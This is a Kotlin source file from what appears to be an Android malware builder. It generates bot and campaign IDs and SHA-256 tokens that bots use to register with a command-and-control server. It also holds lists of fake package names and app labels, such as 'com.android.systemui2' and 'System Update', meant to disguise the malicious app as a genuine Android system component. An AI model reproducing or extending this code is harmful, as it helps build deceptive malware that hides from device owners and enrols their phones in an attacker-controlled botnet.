package com.godseye.generator

import java.security.MessageDigest
import java.util.UUID

object Identity {

    /** New random bot ID — 12 hex chars */
    fun newBotId(): String = UUID.randomUUID().toString().replace("-", "").take(12)

    /** New random gen/campaign ID — 8 hex chars */
    fun newGenId(): String = UUID.randomUUID().toString().replace("-", "").take(8)

    /**
     * Deterministic token = SHA-256(botId + genId + secret).
     * C2 verifies this on registration.
     * [secret] should be the C2 shared secret the operator sets in the server config.
     */
    fun tokenHash(botId: String, genId: String, secret: String): String {
        val input = "$botId:$genId:$secret"
        val md = MessageDigest.getInstance("SHA-256")
        val digest = md.digest(input.toByteArray(Charsets.UTF_8))
        return digest.joinToString("") { "%02x".format(it) }
    }

    /**
     * Suggest a low-profile package name that blends in with AOSP.
     * The operator can override this in the UI.
     */
    val CAMOUFLAGE_PACKAGES = listOf(
        "com.android.systemui2",
        "com.android.settings.ext",
        "com.google.android.gms.ext",
        "com.android.providers.ext",
        "com.android.inputmethod.latin2",
        "com.android.phone.ext",
        "com.android.bluetooth.ext",
        "com.android.nfc.ext",
        "android.process.media2",
        "com.android.keychain2"
    )

    fun randomCamouflagePackage(): String = CAMOUFLAGE_PACKAGES.random()

    val CAMOUFLAGE_LABELS = listOf(
        "System Manager",
        "Device Health",
        "Battery Monitor",
        "Network Service",
        "System Update",
        "Security Service",
        "Device Manager",
        "System Tools",
        "Media Services",
        "Phone Services"
    )

    fun randomCamouflageLabel(): String = CAMOUFLAGE_LABELS.random()
}
